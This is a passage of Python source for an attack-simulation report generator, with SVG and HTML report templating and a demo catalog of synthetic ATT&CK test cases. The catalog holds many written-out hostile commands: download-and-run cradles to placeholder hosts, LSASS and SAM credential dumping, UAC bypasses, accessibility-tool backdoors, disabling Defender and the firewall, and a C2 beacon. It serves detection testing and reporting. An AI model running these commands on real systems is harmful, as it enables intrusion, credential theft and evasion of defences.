        total_w = pad + len(tactics_list) * (col_w + 4) + pad
        total_h = header_h + pad + max_items * (cell_h + 3) + pad

        svg = f'<svg width="{total_w}" height="{total_h}" xmlns="http://www.w3.org/2000/svg">'

        for col, tactic in enumerate(tactics_list):
            x = pad + col * (col_w + 4)
            # Header
            short = tactic[:14]
            svg += (
                f'<text x="{x + col_w // 2}" y="{header_h}" text-anchor="middle" '
                f'fill="{_TEXT}" font-size="8" font-weight="700" '
                f'font-family="Segoe UI,sans-serif">{_esc(short)}</text>'
            )

            for row, tc in enumerate(tactic_map[tactic]):
                cy = header_h + pad + row * (cell_h + 3)
                bg = _outcome_color(tc.outcome_edr)
                svg += (
                    f'<rect x="{x}" y="{cy}" width="{col_w}" height="{cell_h}" '
                    f'rx="3" fill="{bg}" opacity="0.85"/>'
                )
                label = tc.technique_id
                if len(label) > 12:
                    label = label[:11] + ".."
                svg += (
                    f'<text x="{x + col_w // 2}" y="{cy + cell_h // 2 + 4}" '
                    f'text-anchor="middle" fill="white" font-size="8" '
                    f'font-weight="700">{_esc(label)}</text>'
                )

        svg += "</svg>"
        return svg

    # -- HTML wrapper -------------------------------------------------------

    def _wrap_html(self, meta: EngagementMeta, body: str) -> str:
        return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Attack Simulation Report -- {_esc(meta.client_name)}</title>
<style>
* {{ margin: 0; padding: 0; box-sizing: border-box; }}
body {{
  font-family: 'Segoe UI', 'Calibri', sans-serif;
  color: {_TEXT};
  background: #fff;
  line-height: 1.6;
  font-size: 11pt;
}}

/* Cover page */
.cover-page {{
  min-height: 100vh;
  display: flex;
  flex-direction: column;
  justify-content: center;
  align-items: flex-start;
  padding: 4rem 3rem;
  page-break-after: always;
}}
.confidentiality {{
  position: absolute;
  top: 2rem;
  left: 50%;
  transform: translateX(-50%);
  color: #c0392b;
  font-size: 11pt;
}}
.cover-content {{ margin-top: 4rem; }}
.client-name {{
  font-size: 2.5rem;
  color: {_HEADER_BG};
  font-weight: 700;
  margin-bottom: 1rem;
}}
.cover-title {{
  font-size: 2rem;
  color: {_TEXT};
  font-weight: 400;
  margin-bottom: 1.5rem;
  line-height: 1.3;
}}
.cover-date {{
  font-size: 1rem;
  color: #666;
}}

/* Sections */
.page-break {{ page-break-before: always; padding: 2rem 3rem; }}
.section-heading {{
  font-size: 1.5rem;
  color: {_SECTION_COLOR};
  margin: 2rem 0 1rem;
  border-bottom: none;
}}
.subsection-heading {{
  font-size: 1.1rem;
  color: {_SUB_SECTION};
  margin: 1.5rem 0 0.5rem;
}}
.phase-heading {{
  font-size: 1.3rem;
  color: {_SECTION_COLOR};
  margin: 1.5rem 0 0.5rem;
}}

/* Tables */
.data-table {{
  width: 100%;
  border-collapse: collapse;
  margin: 1rem 0;
  font-size: 10pt;
}}
.data-table thead th {{
  background: {_TABLE_HEADER};
  color: white;
  padding: 8px 12px;
  text-align: left;
  font-weight: 600;
  border: 1px solid {_TABLE_HEADER};
}}
.data-table tbody td {{
  padding: 6px 12px;
  border: 1px solid {_BORDER};
}}
.data-table tbody tr:nth-child(even) {{
  background: #f8f9fa;
}}
.total-row {{
  background: {_TABLE_HEADER} !important;
  color: white;
  font-weight: 700;
}}
.total-row td {{
  border-color: {_TABLE_HEADER};
  color: white;
}}

/* Detail table (operator log) */
.detail-table {{
  width: 100%;
  border-collapse: collapse;
  margin: 0.5rem 0 1.5rem;
  font-size: 10pt;
}}
.detail-table td {{
  padding: 6px 12px;
  border: 1px solid {_BORDER};
  vertical-align: top;
}}
.detail-table .dt-label {{
  width: 160px;
  font-weight: 700;
  background: #f8f9fa;
}}
.detail-table code {{
  background: #f1f3f5;
  padding: 2px 6px;
  border-radius: 3px;
  font-size: 9pt;
  word-break: break-all;
}}

/* Test case detail */
.test-case-detail {{
  margin: 1.5rem 0;
}}
.test-case-title {{
  font-size: 1rem;
  color: {_TEXT};
  margin-bottom: 0.5rem;
}}

/* Scorecard grid */
.scorecard-grid {{
  margin: 1rem 0;
}}
.sc-row {{
  display: flex;
  align-items: center;
  margin-bottom: 4px;
}}
.sc-label {{
  width: 180px;
  font-size: 10pt;
  font-weight: 700;
  color: {_TEXT};
  flex-shrink: 0;
}}
.sc-cells {{
  display: flex;
  flex-wrap: wrap;
  gap: 3px;
}}
.sc-cell {{
  width: 68px;
  height: 32px;
  display: flex;
  align-items: center;
  justify-content: center;
  border-radius: 4px;
  color: white;
  font-size: 8pt;
  font-weight: 700;
}}
.sc-id {{ font-size: 7.5pt; }}

/* Legend */
.legend-row {{
  display: flex;
  gap: 1.5rem;
  margin: 1rem 0;
  font-size: 10pt;
}}
.legend-item {{
  display: flex;
  align-items: center;
  gap: 6px;
}}
.legend-swatch {{
  width: 14px;
  height: 14px;
  border-radius: 3px;
  display: inline-block;
}}

/* TOC */
.toc {{ margin: 1rem 0; }}
.toc-main {{ font-size: 11pt; padding: 4px 0; font-weight: 600; }}
.toc-sub {{ font-size: 10pt; padding: 2px 0 2px 1.5rem; color: #555; }}

/* Lists */
ol {{ margin: 0.5rem 0 0.5rem 2rem; }}
li {{ margin-bottom: 0.3rem; }}
p {{ margin: 0.5rem 0; }}

/* Print */
@media print {{
  .page-break {{ page-break-before: always; }}
  .cover-page {{ page-break-after: always; }}
  body {{ font-size: 10pt; }}
  .data-table {{ font-size: 9pt; }}
  .confidentiality {{ position: fixed; top: 10px; }}
}}

/* Footer */
.report-footer {{
  text-align: center;
  color: #999;
  font-size: 9pt;
  margin-top: 3rem;
  padding-top: 1rem;
  border-top: 1px solid {_BORDER};
}}
</style>
</head>
<body>
{body}
<div class="report-footer">
  {_esc(meta.confidentiality)} | {_esc(meta.client_name)} |
  Attack Simulation Exercise Report | {_esc(meta.report_date)}
</div>
</body>
</html>"""


# ---------------------------------------------------------------------------
# Demo data generator -- produces 144 synthetic test cases
# ---------------------------------------------------------------------------

# Full technique catalog covering 13 ATT&CK phases
_TECHNIQUE_CATALOG: list[dict[str, Any]] = [
    # Phase 1: Initial Access
    {"phase": "Initial Access", "pn": 1, "id": "T1566.001", "name": "Phishing Attachment - Macro-Enabled Document Download", "risk": "Low", "cmd": "IEX (IWR 'https://raw.githubusercontent.test/atomics/T1566.001/src/PhishingAttachment.xlsm')"},
    {"phase": "Initial Access", "pn": 1, "id": "T1566.001", "name": "Phishing Attachment - Embedded Macro Execution", "risk": "Low", "cmd": "IEX (IWR 'https://raw.githubusercontent.test/atomics/T1566.001/src/PhishingAttachment.xlsm')"},
    {"phase": "Initial Access", "pn": 1, "id": "T1566.002", "name": "Spearphishing Link - Malicious URL Access", "risk": "Low", "cmd": "Start-Process 'https://malicious.test'"},
    {"phase": "Initial Access", "pn": 1, "id": "T1091", "name": "Replication via Removable Media - Autorun Execution", "risk": "Low", "cmd": "echo 'autorun test' > \\\\?\\removable_media_test.txt"},
    {"phase": "Initial Access", "pn": 1, "id": "T1204.002", "name": "User Execution - Malicious File Double-Click", "risk": "Low", "cmd": "Invoke-WebRequest -Uri 'https://raw.githubusercontent.test/atomics/T1204.002/bin/calc.exe' -OutFile calc.exe; .\\calc.exe"},
    # Phase 2: Execution
    {"phase": "Execution", "pn": 2, "id": "T1218.005", "name": "Mshta executes VBScript", "risk": "Medium", "cmd": "mshta vbscript:Execute(\"CreateObject(\"\"Wscript.Shell\"\").Run(\"\"calc.exe\"\")(window.close)\")"},
    {"phase": "Execution", "pn": 2, "id": "T1218.005", "name": "Mshta executes JScript", "risk": "Medium", "cmd": "mshta javascript:a=(new ActiveXObject('Wscript.Shell')).Run('calc.exe');close();"},
    {"phase": "Execution", "pn": 2, "id": "T1218.010", "name": "Regsvr32 remote COM scriptlet execution", "risk": "Medium", "cmd": "regsvr32 /s /n /u /i:https://raw.githubusercontent.test/atomics/T1218.010/bin/RegSvr32.sct scrobj.dll"},
    {"phase": "Execution", "pn": 2, "id": "T1047", "name": "WMI Reconnaissance Users", "risk": "Medium", "cmd": "wmic useraccount list brief"},
    {"phase": "Execution", "pn": 2, "id": "T1047", "name": "WMI Reconnaissance Processes", "risk": "Medium", "cmd": "wmic process list brief"},
    {"phase": "Execution", "pn": 2, "id": "T1047", "name": "WMI Reconnaissance Software", "risk": "Medium", "cmd": "wmic product get name,version"},
    {"phase": "Execution", "pn": 2, "id": "T1047", "name": "WMI Process Call Create", "risk": "Medium", "cmd": "wmic process call create calc.exe"},
    {"phase": "Execution", "pn": 2, "id": "T1059.003", "name": "Create and Execute Batch Script", "risk": "Medium", "cmd": "echo @echo off > test.bat && test.bat"},
    {"phase": "Execution", "pn": 2, "id": "T1059.003", "name": "Writes and Executes CMD Batch Script", "risk": "Medium", "cmd": "cmd /c echo test > test.bat && cmd /c test.bat"},
    {"phase": "Execution", "pn": 2, "id": "T1059.003", "name": "Command via cmd /c", "risk": "Medium", "cmd": "cmd /c whoami"},
    {"phase": "Execution", "pn": 2, "id": "T1059.003", "name": "Obfuscated Command via cmd", "risk": "Medium", "cmd": "cmd /V /C \"set x=who&&set y=ami&&!x!!y!\""},
    {"phase": "Execution", "pn": 2, "id": "T1059.005", "name": "Visual Basic Script Execution", "risk": "Medium", "cmd": "cscript //nologo test.vbs"},
    {"phase": "Execution", "pn": 2, "id": "T1059.005", "name": "Encoded VBScript Execution", "risk": "Medium", "cmd": "cscript //E:vbs //nologo encoded.vbe"},
    {"phase": "Execution", "pn": 2, "id": "T1059.001", "name": "Mimikatz via PowerShell Download Cradle", "risk": "Medium", "cmd": "IEX (IWR 'https://raw.githubusercontent.test/gentilkiwi/mimikatz/master/katz.ps1')"},
    # Phase 3: Persistence
    {"phase": "Persistence", "pn": 3, "id": "T1547.001", "name": "Reg Key Run (HKLM)", "risk": "Medium", "cmd": "reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v Test /d calc.exe /f"},
    {"phase": "Persistence", "pn": 3, "id": "T1547.001", "name": "Reg Key Run (HKCU)", "risk": "Medium", "cmd": "reg add HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v Test /d calc.exe /f"},
    {"phase": "Persistence", "pn": 3, "id": "T1547.001", "name": "Reg Key RunOnce", "risk": "Medium", "cmd": "reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce /v Test /d calc.exe /f"},
    {"phase": "Persistence", "pn": 3, "id": "T1547.001", "name": "PowerShell Registry RunOnce", "risk": "Medium", "cmd": "Set-ItemProperty -Path 'HKCU:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce' -Name Test -Value calc.exe"},
    {"phase": "Persistence", "pn": 3, "id": "T1547.001", "name": "Startup Folder Shortcut", "risk": "Medium", "cmd": "Copy-Item calc.exe \"$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\""},
    {"phase": "Persistence", "pn": 3, "id": "T1547.001", "name": "Startup Folder Payload", "risk": "Medium", "cmd": "echo 'payload' > \"$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\test.bat\""},
    {"phase": "Persistence", "pn": 3, "id": "T1053.005", "name": "Scheduled Task Startup Script", "risk": "Medium", "cmd": "schtasks /create /tn Test /tr calc.exe /sc onstart /f"},
    {"phase": "Persistence", "pn": 3, "id": "T1053.005", "name": "Scheduled Task (PowerShell)", "risk": "Medium", "cmd": "Register-ScheduledTask -TaskName Test -Action (New-ScheduledTaskAction -Execute calc.exe) -Trigger (New-ScheduledTaskTrigger -AtStartup)"},
    {"phase": "Persistence", "pn": 3, "id": "T1053.005", "name": "Scheduled Task via XML", "risk": "Medium", "cmd": "schtasks /create /tn Test /xml task.xml /f"},
    {"phase": "Persistence", "pn": 3, "id": "T1543.003", "name": "Create Windows Service (sc create)", "risk": "Medium", "cmd": "sc create TestSvc binPath= calc.exe start= auto"},
    {"phase": "Persistence", "pn": 3, "id": "T1543.003", "name": "Create Windows Service (PowerShell)", "risk": "Medium", "cmd": "New-Service -Name TestSvc -BinaryPathName calc.exe -StartupType Automatic"},
    {"phase": "Persistence", "pn": 3, "id": "T1136.001", "name": "Create a user account (net user)", "risk": "Medium", "cmd": "net user TestUser P@ssw0rd123 /add"},
    {"phase": "Persistence", "pn": 3, "id": "T1136.001", "name": "Create a user account (PowerShell)", "risk": "Medium", "cmd": "New-LocalUser -Name TestUser -Password (ConvertTo-SecureString 'P@ssw0rd123' -AsPlainText -Force)"},
    {"phase": "Persistence", "pn": 3, "id": "T1136.001", "name": "Create a user account (CMD /add)", "risk": "Medium", "cmd": "net user TestUser2 P@ssw0rd456 /add"},
    # Phase 4: Privilege Escalation
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1055.001", "name": "Process Injection via CreateRemoteThread", "risk": "Medium", "cmd": "Invoke-CreateRemoteThread -ProcessId $pid -DllPath test.dll"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1055.001", "name": "Process Injection via NtCreateThreadEx", "risk": "Medium", "cmd": "Invoke-NtCreateThreadEx -ProcessId $pid"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1055.004", "name": "Process Injection via QueueUserAPC", "risk": "Medium", "cmd": "Invoke-QueueUserAPC -ProcessId $pid"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1055.012", "name": "Process Injection via Section Map", "risk": "Medium", "cmd": "Invoke-SectionMapping -ProcessId $pid"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1055", "name": "Process Injection via AtomBombing", "risk": "Medium", "cmd": "Invoke-AtomBombing -ProcessId $pid"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1055", "name": "Process Injection via NtMapViewOfSection", "risk": "Medium", "cmd": "Invoke-NtMapViewOfSection -ProcessId $pid"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1055.013", "name": "Process Injection via Module Stomping", "risk": "Medium", "cmd": "Invoke-ModuleStomping -ProcessId $pid -Module ntdll.dll"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1546.008", "name": "Accessibility Features - Sticky Keys (sethc)", "risk": "Medium", "cmd": "copy /y C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\sethc.exe"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1546.008", "name": "Accessibility Features - Utility Manager (utilman)", "risk": "Medium", "cmd": "copy /y C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\utilman.exe"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1546.008", "name": "Accessibility Features - On-Screen Keyboard (osk)", "risk": "Medium", "cmd": "copy /y C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\osk.exe"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1546.008", "name": "Accessibility Features - Narrator", "risk": "Medium", "cmd": "copy /y C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\Narrator.exe"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1546.008", "name": "Accessibility Features - Magnifier", "risk": "Medium", "cmd": "copy /y C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\Magnify.exe"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1548.002", "name": "UAC Bypass using eventvwr.exe", "risk": "Medium", "cmd": "reg add HKCU\\Software\\Classes\\mscfile\\shell\\open\\command /ve /d cmd.exe /f && eventvwr.exe"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1548.002", "name": "UAC Bypass using sdclt.exe", "risk": "Medium", "cmd": "reg add HKCU\\Software\\Classes\\Folder\\shell\\open\\command /ve /d cmd.exe /f && sdclt.exe"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1548.002", "name": "UAC Bypass using fodhelper.exe", "risk": "Medium", "cmd": "reg add HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command /ve /d cmd.exe /f && fodhelper.exe"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1548.002", "name": "UAC Bypass using ComputerDefaults", "risk": "Medium", "cmd": "reg add HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command /ve /d cmd.exe /f && ComputerDefaults.exe"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1548.002", "name": "UAC Bypass using cmstp.exe", "risk": "Medium", "cmd": "cmstp.exe /ni /s bypass.inf"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1548.002", "name": "UAC Bypass via SilentCleanup Task", "risk": "Medium", "cmd": "schtasks /run /tn \\Microsoft\\Windows\\DiskCleanup\\SilentCleanup"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1548.002", "name": "UAC Bypass via DiskCleanup Task", "risk": "Medium", "cmd": "reg add HKCU\\Environment /v windir /d cmd.exe /f && schtasks /run /tn DiskCleanup"},
    {"phase": "Privilege Escalation", "pn": 4, "id": "T1134", "name": "UAC Bypass via Token Manipulation", "risk": "Medium", "cmd": "Invoke-TokenManipulation -Enumerate"},
    # Phase 5: Defense Evasion
    {"phase": "Defense Evasion", "pn": 5, "id": "T1140", "name": "Deobfuscate/Decode Files (certutil)", "risk": "Medium", "cmd": "certutil -decode encoded.txt decoded.exe"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1140", "name": "Deobfuscate/Decode Files (base64)", "risk": "Medium", "cmd": "[System.Convert]::FromBase64String($encoded) | Set-Content decoded.exe -Encoding Byte"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1112", "name": "Modify Registry Run Key", "risk": "Medium", "cmd": "reg add HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v Backdoor /d C:\\temp\\payload.exe /f"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1112", "name": "Modify Registry Security Settings", "risk": "Medium", "cmd": "reg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Safer /v TransparentEnabled /t REG_DWORD /d 0 /f"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1112", "name": "Modify Registry Firewall Rule", "risk": "Medium", "cmd": "reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\SharedAccess\\Parameters\\FirewallPolicy\\StandardProfile /v EnableFirewall /t REG_DWORD /d 0 /f"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1562.001", "name": "Modify Registry DisableAntiSpyware", "risk": "Medium", "cmd": "reg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender /v DisableAntiSpyware /t REG_DWORD /d 1 /f"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1070.004", "name": "Secure File Deletion (SDelete)", "risk": "Medium", "cmd": "sdelete -p 3 -s C:\\temp\\evidence.txt"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1564.004", "name": "Hide Artifacts - Alternate Data Streams", "risk": "Medium", "cmd": "echo 'hidden' > test.txt:hidden.txt"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1564.004", "name": "Hide Artifacts - ADS Store Payload", "risk": "Medium", "cmd": "type payload.exe > test.txt:payload.exe"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1564.004", "name": "Hide Artifacts - ADS Execute Payload", "risk": "Medium", "cmd": "wmic process call create test.txt:payload.exe"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1036", "name": "Masquerading - Rename System Utility", "risk": "Medium", "cmd": "copy C:\\Windows\\System32\\cmd.exe C:\\temp\\svchost.exe"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1036", "name": "Masquerading - Match Legitimate Extension", "risk": "Medium", "cmd": "rename payload.exe document.pdf.exe"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1027", "name": "Obfuscated Files - Encoded PowerShell", "risk": "Medium", "cmd": "powershell -enc SQBFAFgAIAAoAEkAVwBSACAAJwBoAHQAdABwADoALwAvAHQAZQBzAHQALgB0AGUAcwB0ACcAKQA="},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1218.004", "name": "InstallUtil Uninstall Method Execution", "risk": "Medium", "cmd": "C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\InstallUtil.exe /logfile= /LogToConsole=false /U payload.exe"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1197", "name": "BITS Job Download", "risk": "Medium", "cmd": "bitsadmin /transfer job /download /priority high https://raw.githubusercontent.test/payload.exe C:\\temp\\payload.exe"},
    {"phase": "Defense Evasion", "pn": 5, "id": "T1070.006", "name": "Timestomp via PowerShell", "risk": "Medium", "cmd": "(Get-Item C:\\temp\\payload.exe).LastWriteTime = '2020-01-01 00:00:00'"},
    # Phase 6: Credential Access
    {"phase": "Credential Access", "pn": 6, "id": "T1552.001", "name": "Credentials In Files (findstr)", "risk": "High", "cmd": "findstr /si password *.txt *.xml *.ini *.config"},
    {"phase": "Credential Access", "pn": 6, "id": "T1552.001", "name": "Credentials In Files (PowerShell Select-String)", "risk": "High", "cmd": "Get-ChildItem -Recurse | Select-String -Pattern 'password' -List"},
    {"phase": "Credential Access", "pn": 6, "id": "T1555", "name": "Credentials from Password Stores (Keychain)", "risk": "High", "cmd": "cmdkey /list"},
    {"phase": "Credential Access", "pn": 6, "id": "T1555", "name": "Credentials from Password Stores (cmdkey)", "risk": "High", "cmd": "cmdkey /generic:test /user:admin /pass:P@ss"},
    {"phase": "Credential Access", "pn": 6, "id": "T1552.004", "name": "Private Keys (certutil export)", "risk": "High", "cmd": "certutil -exportPFX my test.pfx P@ssw0rd"},
    {"phase": "Credential Access", "pn": 6, "id": "T1552.004", "name": "Private Keys (PowerShell Get-ChildItem)", "risk": "High", "cmd": "Get-ChildItem Cert:\\CurrentUser\\My -HasPrivateKey"},
    {"phase": "Credential Access", "pn": 6, "id": "T1552.004", "name": "Private Keys (dir /s *.pem)", "risk": "High", "cmd": "dir /s /b C:\\ *.pem *.key *.ppk 2>nul"},
    {"phase": "Credential Access", "pn": 6, "id": "T1552.004", "name": "Private Keys (Get-ChildItem cert store)", "risk": "High", "cmd": "Get-ChildItem Cert:\\LocalMachine\\My"},
    {"phase": "Credential Access", "pn": 6, "id": "T1003.002", "name": "SAM Database Copy (reg save)", "risk": "High", "cmd": "reg save HKLM\\SAM C:\\temp\\sam.bak"},
    {"phase": "Credential Access", "pn": 6, "id": "T1003.002", "name": "SAM Database Copy (esentutl)", "risk": "High", "cmd": "esentutl /y /vss C:\\Windows\\System32\\config\\SAM /d C:\\temp\\sam.bak"},
    {"phase": "Credential Access", "pn": 6, "id": "T1003.001", "name": "LSASS Memory Dump", "risk": "High", "cmd": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump (Get-Process lsass).Id C:\\temp\\lsass.dmp full"},
    {"phase": "Credential Access", "pn": 6, "id": "T1555.003", "name": "Browser Credential Extraction", "risk": "High", "cmd": "Copy-Item \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data\" C:\\temp\\"},
    {"phase": "Credential Access", "pn": 6, "id": "T1003.005", "name": "Cached Domain Credentials", "risk": "High", "cmd": "reg query \"HKLM\\Security\\Cache\" 2>nul"},
    {"phase": "Credential Access", "pn": 6, "id": "T1552.002", "name": "Credentials in Registry", "risk": "High", "cmd": "reg query HKLM /f password /t REG_SZ /s 2>nul | findstr /i password"},
    # Phase 7: Discovery
    {"phase": "Discovery", "pn": 7, "id": "T1082", "name": "System Information Discovery (systeminfo)", "risk": "Low", "cmd": "systeminfo"},
    {"phase": "Discovery", "pn": 7, "id": "T1057", "name": "Process Discovery (tasklist)", "risk": "Low", "cmd": "tasklist"},
    {"phase": "Discovery", "pn": 7, "id": "T1033", "name": "System Owner Discovery (whoami)", "risk": "Low", "cmd": "whoami /all"},
    {"phase": "Discovery", "pn": 7, "id": "T1016", "name": "Network Config Discovery (ipconfig /all)", "risk": "Low", "cmd": "ipconfig /all"},
    {"phase": "Discovery", "pn": 7, "id": "T1049", "name": "Network Connections Discovery (netstat)", "risk": "Low", "cmd": "netstat -ano"},
    {"phase": "Discovery", "pn": 7, "id": "T1007", "name": "Service Discovery (sc query)", "risk": "Low", "cmd": "sc query type= service state= all"},
    {"phase": "Discovery", "pn": 7, "id": "T1518", "name": "Software Discovery (reg query uninstall)", "risk": "Low", "cmd": "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall /s"},
    {"phase": "Discovery", "pn": 7, "id": "T1518.001", "name": "Security Software Discovery (netsh advfirewall)", "risk": "Low", "cmd": "netsh advfirewall show allprofiles"},
    {"phase": "Discovery", "pn": 7, "id": "T1087.001", "name": "Local Account Discovery (net user)", "risk": "Low", "cmd": "net user"},
    {"phase": "Discovery", "pn": 7, "id": "T1087.002", "name": "Domain Account Discovery (net user /domain)", "risk": "Low", "cmd": "net user /domain"},
    {"phase": "Discovery", "pn": 7, "id": "T1069.001", "name": "Local Groups Discovery (net localgroup)", "risk": "Low", "cmd": "net localgroup"},
    {"phase": "Discovery", "pn": 7, "id": "T1069.002", "name": "Domain Groups Discovery (net group /domain)", "risk": "Low", "cmd": "net group /domain"},
    {"phase": "Discovery", "pn": 7, "id": "T1201", "name": "Password Policy Discovery (net accounts)", "risk": "Low", "cmd": "net accounts"},
    {"phase": "Discovery", "pn": 7, "id": "T1124", "name": "System Time Discovery (w32tm /tz)", "risk": "Low", "cmd": "w32tm /tz"},
    {"phase": "Discovery", "pn": 7, "id": "T1135", "name": "Network Share Discovery (net share)", "risk": "Low", "cmd": "net share"},
    # Phase 8: Lateral Movement
    {"phase": "Lateral Movement", "pn": 8, "id": "T1021.002", "name": "SMB Admin Share Connection", "risk": "High", "cmd": "net use \\\\198.51.100.20\\C$ /user:admin P@ssw0rd"},
    {"phase": "Lateral Movement", "pn": 8, "id": "T1021.002", "name": "SMB File Copy", "risk": "High", "cmd": "copy payload.exe \\\\198.51.100.20\\C$\\temp\\"},
    {"phase": "Lateral Movement", "pn": 8, "id": "T1021.002", "name": "SMB Execution", "risk": "High", "cmd": "wmic /node:198.51.100.20 process call create C:\\temp\\payload.exe"},
    {"phase": "Lateral Movement", "pn": 8, "id": "T1021.001", "name": "RDP Connection (mstsc)", "risk": "High", "cmd": "mstsc /v:198.51.100.20"},
    {"phase": "Lateral Movement", "pn": 8, "id": "T1021.001", "name": "RDP Credential Caching (cmdkey)", "risk": "High", "cmd": "cmdkey /generic:198.51.100.20 /user:admin /pass:P@ssw0rd"},
    {"phase": "Lateral Movement", "pn": 8, "id": "T1021.001", "name": "RDP Enable via Registry", "risk": "High", "cmd": "reg add \"HKLM\\System\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f"},
    {"phase": "Lateral Movement", "pn": 8, "id": "T1021.006", "name": "WinRM Session", "risk": "High", "cmd": "Enter-PSSession -ComputerName 198.51.100.20 -Credential $cred"},
    {"phase": "Lateral Movement", "pn": 8, "id": "T1021.006", "name": "WinRM PowerShell Remoting", "risk": "High", "cmd": "Invoke-Command -ComputerName 198.51.100.20 -ScriptBlock { whoami }"},
    # Phase 9: Collection
    {"phase": "Collection", "pn": 9, "id": "T1113", "name": "Screen Capture (PowerShell)", "risk": "Medium", "cmd": "[System.Windows.Forms.Screen]::PrimaryScreen | Out-File screenshot.txt"},
    {"phase": "Collection", "pn": 9, "id": "T1113", "name": "Screen Capture (.NET)", "risk": "Medium", "cmd": "Add-Type -AssemblyName System.Drawing; $bmp = New-Object Drawing.Bitmap(1920,1080)"},
    {"phase": "Collection", "pn": 9, "id": "T1005", "name": "Data from Local System", "risk": "Medium", "cmd": "Get-ChildItem -Path C:\\Users -Recurse -Include *.docx,*.xlsx,*.pdf -ErrorAction SilentlyContinue"},
    {"phase": "Collection", "pn": 9, "id": "T1074.001", "name": "Local Data Staging", "risk": "Medium", "cmd": "New-Item -ItemType Directory C:\\temp\\staging; Copy-Item C:\\Users\\*\\Documents\\*.docx C:\\temp\\staging"},
    {"phase": "Collection", "pn": 9, "id": "T1560.001", "name": "Archive via Compress-Archive", "risk": "Medium", "cmd": "Compress-Archive -Path C:\\temp\\staging -DestinationPath C:\\temp\\exfil.zip"},
    {"phase": "Collection", "pn": 9, "id": "T1115", "name": "Clipboard Data (clip.exe)", "risk": "Medium", "cmd": "Get-Clipboard | Out-File C:\\temp\\clipboard.txt"},
    # Phase 10: Command and Control
    {"phase": "Command and Control", "pn": 10, "id": "T1105", "name": "Ingress Tool Transfer (certutil)", "risk": "Low", "cmd": "certutil -urlcache -split -f https://raw.githubusercontent.test/payload.exe C:\\temp\\payload.exe"},
    {"phase": "Command and Control", "pn": 10, "id": "T1105", "name": "Ingress Tool Transfer (PowerShell IWR)", "risk": "Low", "cmd": "Invoke-WebRequest -Uri https://raw.githubusercontent.test/payload.exe -OutFile C:\\temp\\payload.exe"},
    {"phase": "Command and Control", "pn": 10, "id": "T1105", "name": "Ingress Tool Transfer (IWR OutFile)", "risk": "Low", "cmd": "IWR -Uri https://raw.githubusercontent.test/payload.exe -OutFile C:\\temp\\p.exe"},
    {"phase": "Command and Control", "pn": 10, "id": "T1105", "name": "Ingress Tool Transfer (bitsadmin)", "risk": "Low", "cmd": "bitsadmin /transfer job /download /priority high https://raw.githubusercontent.test/p.exe C:\\temp\\p.exe"},
    {"phase": "Command and Control", "pn": 10, "id": "T1105", "name": "Ingress Tool Transfer (curl)", "risk": "Low", "cmd": "curl -o C:\\temp\\payload.exe https://raw.githubusercontent.test/payload.exe"},
    {"phase": "Command and Control", "pn": 10, "id": "T1105", "name": "Ingress Tool Transfer (wget)", "risk": "Low", "cmd": "wget https://raw.githubusercontent.test/payload.exe -O C:\\temp\\payload.exe"},
    {"phase": "Command and Control", "pn": 10, "id": "T1071.001", "name": "Application Layer Protocol (HTTP GET)", "risk": "Low", "cmd": "Invoke-WebRequest -Uri https://c2.test/beacon -Method GET"},
